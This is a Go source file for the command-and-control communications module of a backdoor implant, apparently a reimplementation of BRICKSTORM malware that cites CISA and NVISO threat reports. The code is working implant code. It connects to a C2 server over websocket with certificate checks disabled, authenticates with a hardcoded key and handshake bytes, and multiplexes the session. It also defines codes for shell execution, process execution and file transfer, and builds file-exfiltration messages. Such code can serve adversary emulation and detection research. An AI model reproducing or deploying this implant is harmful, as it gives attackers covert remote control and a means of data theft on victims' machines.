package comms

import (
	"bytes"
	"crypto/tls"
	"fmt"
	"net/http"
	"net/url"
	"time"

	"brickstorm/logger"
	"brickstorm/util"
	"brickstorm/wssotp/comms/wsconn"

	"github.com/gorilla/websocket"
	"github.com/hashicorp/yamux"
)

const (
	HEARTBEAT_CODE    = 100
	SUCCESS_CODE      = 200
	ERROR_CODE        = 500
	WEB_SERVER_CODE   = 92
	SHELL_EXEC_CODE   = 15
	PROCESS_EXEC_CODE = 20

	AUTH_KEY     = "brickstorm"
	AUTH_ERR_MSG = "Handshake failed"

	DOWNLOAD_TASK   = "put-file"
	UPLOAD_TASK     = "get-file"
	UPLOAD_COMPLETE = "done"

	REATTEMPT_COMMS_WAIT = 60 * time.Second
	WS_URI               = "/api"
	USE_HTTPS            = true
)

var (
	SERVER_AUTH_ACK = []byte{0xDF, 0xCC, 0xFE}
	CLIENT_AUTH_ACK = []byte{0xFE, 0xCC, 0xCC}
)

type AuthMessage struct {
	Code int    `json:"code"`
	Ack  []byte `json:"ack"`
}

type ClientMessage struct {
	Code      int      `json:"code,omitempty"`
	Data      string   `json:"data,omitempty"`
	FileBytes []byte   `json:"filebytes,omitempty"`
	FileInfo  []string `json:"fileinfo,omitempty"`
}

type ServerMessage struct {
	Code     int    `json:"code,omitempty"`
	Handler  int    `json:"handler,omitempty"`
	Endpoint string `json:"endpoint,omitempty"`
	Data     []byte `json:"data,omitempty"`
	FilePath string `json:"filepath,omitempty"`
	Append   string `json:"append,omitempty"`
	Offset   int    `json:"offset,omitempty"`
}

/*
ConnectSocket

	About:
		Sends HTTP(S) -> Websocket request to the C2 server to establish the connection. Will loop until connection
		is established successfully.
	Returns:
		Pointer to the websocket connection.
*/
func ConnectSocket() *yamux.Session {
	// set vars for HTTP/S
	scheme := "ws"
	tlsConfig := &tls.Config{}
	if USE_HTTPS {
		scheme = "wss"
		tlsConfig.InsecureSkipVerify = true // skip cert check
	} else {
		tlsConfig = nil
	}

	u := url.URL{Scheme: scheme, Host: C2_SERVER_IP, Path: WS_URI}
	header := http.Header{}
	header.Add("Authorization", util.GetUuid())
	dialer := websocket.Dialer{
		TLSClientConfig: tlsConfig,
	}

	logger.Info("Attempting to establish websocket connection with C2")
	var session *yamux.Session
	for {
		wsConn, _, err := dialer.Dial(u.String(), header)
		if err != nil {
			logger.Error(fmt.Sprintf("Failed to establish websocket connection, reattempting in %s: %s", REATTEMPT_COMMS_WAIT, err.Error()))
			time.Sleep(REATTEMPT_COMMS_WAIT)
			continue
		} else {
			logger.Success("Websocket connection created.")

			// Wrap websocket connection
			conn := wsconn.NewWsNetConn(wsConn)

			// Perform nested TLS handshake
			logger.Info("Establishing nested TLS connection...")
			tlsConn := tls.Client(conn, &tls.Config{
				InsecureSkipVerify: true,
			})
			if err := tlsConn.Handshake(); err != nil {
				logger.Error(fmt.Sprintf("Nested TLS handshake failed, dropping connection and reattempting in %s: %s", REATTEMPT_COMMS_WAIT, err.Error()))
				tlsConn.Close()
				time.Sleep(REATTEMPT_COMMS_WAIT)
				continue
			}
			logger.Success("Nested TLS connection established")

			// Perform manual handshake
			logger.Info("Performing handshake...")
			if ok := performManualHandshake(tlsConn); !ok {
				logger.Error(fmt.Sprintf("Failed to perform manual handshake with C2, dropping connection and reattempting in %s", REATTEMPT_COMMS_WAIT))
				if err := wsconn.WriteJSON(tlsConn, ClientMessage{Code: ERROR_CODE, Data: AUTH_ERR_MSG}); err != nil {
					logger.Error(fmt.Sprintf("Failed to write error message to C2: %s", err.Error()))
				}
				tlsConn.Close()
				time.Sleep(REATTEMPT_COMMS_WAIT)
				continue
			}
			logger.Success("Handshake completed successfully")

			// multiplex the connection
			logger.Info("Handing connection off to Yamux...")
			session, err = yamux.Server(tlsConn, nil)
			if err != nil {
				logger.Error(fmt.Sprintf("Yamux server session failed, dropping connection and reattempting in %s: %s", REATTEMPT_COMMS_WAIT, err.Error()))
				conn.Close()
				time.Sleep(REATTEMPT_COMMS_WAIT)
				continue
			}
			logger.Success("Connection successfully multiplexed")
			break
		}
	}
	return session
}

/*
performManualHandshake

	About:
		Performs manual handshake with C2 server. Will send authentication key for verification, and then exchange
		acknowledgement messages.
	Returns:
		Bool indicating whether the handshake was completed successfully (True if successful, False if failed)
	CTI:
		https://www.cisa.gov/news-events/analysis-reports/ar25-338a
		https://blog.nviso.eu/wp-content/uploads/2025/04/NVISO-BRICKSTORM-Report.pdf
*/
func performManualHandshake(tlsConn *tls.Conn) bool {
	// Send AuthKey
	if err := wsconn.WriteJSON(tlsConn, ClientMessage{Code: SUCCESS_CODE, Data: AUTH_KEY}); err != nil {
		logger.Error(fmt.Sprintf("Failed to write auth code to C2: %s", err.Error()))
		return false
	}

	// Wait for server ACK
	var ackResp AuthMessage
	if err := wsconn.ReadJSON(tlsConn, &ackResp); err != nil {
		logger.Error(fmt.Sprintf("Failed to read handshake message: %s", err.Error()))
		return false
	}

	// Check if ACK response matches expected, and send final ACK back
	if !bytes.Equal(ackResp.Ack, SERVER_AUTH_ACK) {
		logger.Error(fmt.Sprintf("C2 ACK response does not match expected: %x =/= %x", ackResp.Ack, SERVER_AUTH_ACK))
		return false
	}

	if err := wsconn.WriteJSON(tlsConn, AuthMessage{Code: SUCCESS_CODE, Ack: CLIENT_AUTH_ACK}); err != nil {
		logger.Error(fmt.Sprintf("Failed to write handshake ACK to C2: %s", err.Error()))
		return false
	}
	return true
}

/*
CreateHeartbeatResponse

	About:
		Crafts a general heartbeat message to send to the C2 server.
	Returns:
		Client message struct
*/
func CreateHeartbeatResponse() ClientMessage {
	return ClientMessage{Code: HEARTBEAT_CODE}
}

/*
CreateTaskResponse

	About:
		Crafts a task output message to send to the C2 server.
	Returns:
		Client message struct
*/
func CreateTaskResponse(taskOutput string) ClientMessage {
	return ClientMessage{Code: SUCCESS_CODE, Data: taskOutput}
}

/*
CreateUploadResponse

	About:
		Crafts a file exfil message to send to the C2 server.
	Returns:
		Client message struct
*/
func CreateUploadResponse(bytes []byte) ClientMessage {
	resp := ClientMessage{Code: SUCCESS_CODE, FileBytes: bytes}
	if len(bytes) == 0 {
		resp.Data = UPLOAD_COMPLETE
	}
	return resp
}

/*
CreateErrorResponse

	About:
		Crafts an error message to send to the C2 server.
	Returns:
		Client message struct
*/
func CreateErrorResponse(err error) ClientMessage {
	return ClientMessage{Code: ERROR_CODE, Data: err.Error()}
}
